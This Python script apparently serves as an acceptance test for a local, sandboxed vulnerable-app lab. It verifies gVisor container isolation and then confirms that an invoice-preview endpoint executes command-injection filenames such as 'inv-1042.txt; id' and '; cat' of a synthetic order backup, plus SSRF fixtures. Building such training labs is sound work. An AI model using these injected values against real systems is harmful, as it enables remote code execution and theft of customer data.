#!/usr/bin/env python3
"""Read-only topology and bounded synthetic HTTP acceptance for local L8 gVisor lab.

No reset/restart or permanent application data changes. Only normal temporary IPC.
Never prints credentials, JWTs or full response bodies.
"""
import argparse
import json
import subprocess
import time
import uuid
from urllib.error import HTTPError, URLError
from urllib.parse import urlparse
from urllib.request import build_opener, ProxyHandler, Request

HTTP = build_opener(ProxyHandler({}))


def require(yes, description):
    if not yes:
        raise AssertionError(description)
    print("PASS:", description, flush=True)


def inspect_container(name):
    data = subprocess.check_output(["docker", "container", "inspect", name],
                                   text=True, stderr=subprocess.DEVNULL, timeout=15)
    return json.loads(data)[0]


def inspect_volume(name):
    data = subprocess.check_output(["docker", "volume", "inspect", name],
                                   text=True, stderr=subprocess.DEVNULL, timeout=15)
    return json.loads(data)[0]


def topology():
    app = inspect_container("xpup-student-local-app-1")
    worker = inspect_container("xpup-student-local-invoice-worker-1")
    require(app["State"]["Running"] and worker["State"]["Running"], "app and worker running")
    require("XPUP_INVOICE_PREVIEW=1" in app["Config"]["Env"], "invoice route enabled")
    h = worker["HostConfig"]
    require(h["Runtime"] == "runsc" and h["NetworkMode"] == "none", "gVisor worker with no network")
    require(h["ReadonlyRootfs"] and not h["Privileged"] and
            "ALL" in (h.get("CapDrop") or []), "read-only root and no capabilities")
    require(worker["Config"]["User"] == "33:33", "sandbox unprivileged user")
    require(h["Memory"] == 268435456 and h["PidsLimit"] == 64 and
            h["NanoCpus"] == 250000000, "worker resource limits")
    require(all(not h.get(k) for k in ("Devices", "DeviceRequests", "PortBindings",
                                     "CapAdd", "VolumesFrom")), "no devices, ports or added capabilities")
    require(not any("/var/run/docker.sock" in str(m) for m in worker["Mounts"]),
            "Docker socket absent")
    want = (
        ("app", app, {"/exchange/in": ("xpup-student-local_invoice_inbox", True),
                      "/exchange/out": ("xpup-student-local_invoice_outbox", False)}),
        ("worker", worker, {"/exchange/in": ("xpup-student-local_invoice_inbox", False),
                           "/exchange/out": ("xpup-student-local_invoice_outbox", True)})
    )
    for label, obj, mounts in want:
        actual = {m["Destination"]: (m.get("Name"), m["RW"]) for m in obj["Mounts"]
                  if m["Destination"].startswith("/exchange/")}
        require(actual == mounts, label + " one-way IPC volumes")
    for suffix in ("invoice_inbox", "invoice_outbox"):
        vol = inspect_volume("xpup-student-local_" + suffix)
        opts = vol.get("Options") or {}
        require(opts.get("type") == "tmpfs" and opts.get("device") == "tmpfs" and
                "size=8m" in opts.get("o", "").split(","), suffix + " bounded RAM volume")


def request(base, method, route, body=None, token=None, content_type=None):
    headers = {"Accept": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    if content_type:
        headers["Content-Type"] = content_type
    req = Request(base + route, method=method, data=body, headers=headers)
    try:
        try:
            with HTTP.open(req, timeout=12) as res:
                code, raw = res.status, res.read(65537)
        except HTTPError as exc:
            code, raw = exc.code, exc.read(65537)
        return code, json.loads(raw)
    except (URLError, ValueError):
        raise RuntimeError("HTTP request failed or invalid JSON") from None


def preview(base, token, document, mode="legacy"):
    boundary = uuid.uuid4().hex
    payload = (f'--{boundary}\r\nContent-Disposition: form-data; name="file"; '
               f'filename="invoice.json"\r\nContent-Type: application/json\r\n\r\n').encode()
    payload += json.dumps({"invoice": "TB-1042", "document": document}).encode()
    payload += f"\r\n--{boundary}--\r\n".encode()
    return request(base, "POST", "/rest/invoice/preview/" + mode, payload,
                   token, "multipart/form-data; boundary=" + boundary)


def acceptance(base):
    code, data = request(base, "GET", "/rest/invoice/preview/status")
    require(code == 200 and data.get("enabled") is True, "invoice route enabled via HTTP")
    code, data = request(base, "POST", "/rest/user/login",
                         json.dumps({"email": "a@lab.test",
                                     "password": "LabPasswordA15chars!"}).encode(),
                         content_type="application/json")
    require(code == 200, "synthetic customer login")
    token = data["authentication"]["token"]
    for label, document, expected in (
        ("original invoice", "inv-1042.txt", "TB-1042"),
        ("real shell id", "inv-1042.txt; id", "uid=33(www-data)"),
        ("sandbox cwd", "inv-1042.txt; pwd", "/srv/toxic-bar"),
        ("isolated synthetic backup",
         "inv-1042.txt; cat /var/backups/toxic-bar/orders-2026-11-29.csv",
         "alex.vesely@example.test")
    ):
        time.sleep(1.15)  # App enforces 1-second per-instance cooldown
        code, data = preview(base, token, document)
        answer = data.get("data") or {}
        require(code == 200 and answer.get("ok") is True and
                expected in answer.get("output", ""), label)
    time.sleep(1.15)
    code, _ = preview(base, token, "inv-1042.txt; id", mode="strict")
    require(code == 400, "strict mode denies injected filename")
    code, data = request(base, "POST", "/rest/url-preview",
                         json.dumps({"url": "http://fixture-public/"}).encode(),
                         token, "application/json")
    require(code == 200 and data.get("data", {}).get("title") == "Produkt V",
            "public SSRF fixture")
    code, data = request(base, "POST", "/rest/url-preview",
                         json.dumps({"url": "http://fixture-canary/"}).encode(),
                         token, "application/json")
    require(code == 200 and "publicId" in data.get("data", {}).get("title", ""),
            "SSI fixture reflects synthetic local orders")


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", default="http://127.0.0.1:3000")
    args = parser.parse_args()
    parsed = urlparse(args.url)
    require(parsed.scheme == "http" and parsed.hostname in ("127.0.0.1", "localhost")
            and parsed.path in ("", "/"), "target is local loopback")
    topology()
    acceptance(args.url.rstrip("/"))
    print("LOCAL L8 GVISOR INVOICE RCE PASS", flush=True)


if __name__ == "__main__":
    try:
        main()
    except (AssertionError, KeyError, TypeError, RuntimeError,
            subprocess.CalledProcessError, subprocess.TimeoutExpired) as exc:
        print("FAIL:", str(exc) if isinstance(exc, AssertionError)
              else type(exc).__name__, flush=True)
        raise SystemExit(1)
